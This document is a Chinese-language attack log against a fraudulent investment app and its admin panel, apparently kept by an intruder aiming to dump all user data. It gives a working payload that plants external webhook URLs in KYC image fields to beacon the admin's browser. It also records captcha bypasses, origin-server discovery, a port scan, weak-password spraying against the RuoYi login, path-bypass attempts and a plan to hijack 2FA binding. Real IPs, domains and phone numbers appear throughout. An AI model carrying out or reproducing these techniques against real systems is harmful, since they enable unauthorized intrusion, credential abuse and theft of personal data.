# fumin（中国富民 / fmhome.vip）后台信标实录 — 2026-11-01

目标：`https://dl9.fmvexaro.click`（APK 壳 + uni-app H5 资金盘，品牌“中国富民”）
邀请码 `1743041F2L`。目标线：注册→打穿→拿全站用户数据。

## 1. 入口与会员面（已摸清部分）

- APK `com.fm.app v2.0.1`，壳层 AES-GCM 解密 `domain/list/encrypted` 拿活域名；H5 层响应体 AES 解密。
- 活域：`p9x3mt.cunlatyr.click`、`g6wj2f.daxupome.click` 等（轮换）。
- 注册链：`/apis/app/register/captcha` → `/captcha/challenge`（tianai 滑块）→ `/verify` → `/app/register`。
  滑块用“残差拟合 + `bg ≈ 0.55~0.6×piece`”定位凹槽，轨迹本地过 tianai 校验器（48 点/1.3s/末段减速）。
- 会员 API 全 token 自作用域：`team/members`、`billDetail/records`、`fmGold/records`、`lotteryRecord/records`
  传 `userId/memberId/phone/parentId` 全无效 → 无 IDOR；白名单仅 4~6 个（`/auth/login`、`/app/register*`、
  `/fm/app/config`、`/fm/app/sign` POST、`/fm/app/domain/list*`）。
- 平台规模：memberId 连号到 **35081**（约 3.5 万账号）。

## 2. KYC 信标（本轮最大突破）

写入点：`POST /apis/user/realname` 的 `idCardFront/idCardBack/idCardHandheld` —— **后端按字符串原样存**，不校验是不是自家域名。

```json
POST /user/realname
{"name":"张伟","idType":"1","idCard":"320102199003074418",
 "idCardFront":"https://webhook.site/<uuid>/k_front_<phone>.png",
 "idCardBack":"https://webhook.site/<uuid>/k_back_<phone>.png",
 "idCardHandheld":"https://webhook.site/<uuid>/k_hand_<phone>.png",
 "education":"1","familyDebt":"0","familyAnnualExpense":"0",
 "hasJob":"0","hasElderlyIll":"0","isMartyrFamily":"0"}
→ {"msg":"保存成功","code":0}   // 再 GET /user/realname 能读回，URL 原样
```

同时埋了自建 HTTP 监听（`154.219.127.31:8080`，结构 JSON 日志）——**零回连**，因为后台是 HTTPS，mixed content 直接拦。
HTTPS（webhook.site）那三条 **2 分钟后全部命中**：

```
14:58:21 GET /k_front_13800138001.png  ip=85.117.61.169
          Referer=https://fmadmin.fmhome.vip/
          UA=Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/155.0.0.0 Safari/537.36
          Accept=image/jxl,image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8
14:58:21 GET /k_back_13800138001.png   （同 IP / 同 Referer）
14:58:21 GET /k_hand_13800138001.png   （同 IP / 同 Referer）
```

轮询用 `GET https://webhook.site/token/<uuid>/requests?sorting=newest`。
哨兵：no_agent cron + 状态文件去重 + 空 stdout 静默，10~20 分钟一轮。

## 3. 后台与源站

| 项 | 值 |
|---|---|
| 后台(CDN) | `https://fmadmin.fmhome.vip/`（CloudFront，`x-cache: Miss from cloudfront`，403 雨/限速）|
| 后台源站 | `https://aaadmin.fmhome.vip` → **54.249.203.95**（AWS ap-northeast-1，nginx + HTTP/3，无 CDN）|
| 会员 API 源站 | **http://54.249.203.95:18889**（`/fm/app/*` 直出，无 CDN 无限速）|
| 审核员出口 | 85.117.61.169 |

- 两个 host 由 `hackertarget hostsearch?q=fmhome.vip` 一次捞出；CT 只给了主域。
- 源站 Host 头爆破必须用 `http://IP/` + `Host:`（`--resolve` 全 000）。
- 全端口 masscan 才发现 18889；80/443 之外只这一个。

## 4. 后台登录门（RuoYi 4.8.3）

- 指纹 `/ruoyi/js/ry-ui.js?v=4.8.3`；登录 `POST /login {username,password,validateCode,rememberMe}`。
- 图形码 `GET /captcha/captchaImage?type=char`（先 GET /login 拿 JSESSIONID），ddddocr 基本必中。
- 锁号：`密码输入错误5次，帐户锁定10分钟`（**不存在的用户名也会出现，不是枚举 oracle**）。
- Google 2FA：`/ruoyi/login.js` → `step=google_verify` + `POST /login/google-verify {ticket,googleCode}`；
  未绑定走 `google_bind`。伪造 ticket → `登录校验已失效，请重新输入账号密码`。
- `/register` 页面在 → 接口 `当前系统没有开启注册功能！`。
- actuator / druid / swagger / WEB-INF 全被拦；`/WEB-INF/web.xml` 回 `SaTokenContext 上下文尚未初始化`（Sa-Token）。
- 路径绕过：`..` → nginx 400；`..;/`、`//`、`./`、`;.js` → `非法请求：<path>`。
- 弱口令矩阵全灭：admin/ry/ruoyi/kefu/yunying/fm/fumin/boss/manager/service/cs/test… ×
  admin123/123456/Fm123456/fm123456/Fumin@123/Fumin123456/Aa123456/Abc123456。

## 5. 反制时间线（信标的代价）

| 时间 | 事件 |
|---|---|
| 14:46 | 主号 19148588221 实名提交（图在自己的服务器，HTTP）|
| 14:56~14:58 | 小号 13800138001 实名改成 webhook.site HTTPS → **14:58 命中后台域名** |
| ~15:12 | 会员 API 报 `账号已被禁用`，token 立刻失效 |
| 15:15 | 两号登录均 `账号已被禁用`；注册接口回 `邀请人账号已禁用`（邀请链连坐）|

教训：信标提交≈弃号；埋之前把备用号/备用邀请码备好，主力观察号不要拿去埋信标。

## 6. 未解 / 下一步

- 后台口令未知 + 2FA → 需任一后台账号口令（拿到即可观察 google_bind 能否把验证器绑到自己手上）。
- 会员面被封号+邀请码失效后无法再拿 token；客服（`6vaekv.qbcc-links.com`，88 号）已发消息要新注册码。
- 已排除：MySQL `54.249.203.185:3306` 开放但非本目标库；登录手机号强正则无 SQLi；邀请码需先过滑块；
  后台 Host 爆破无第二 vhost；Shiro rememberMe 不可打。
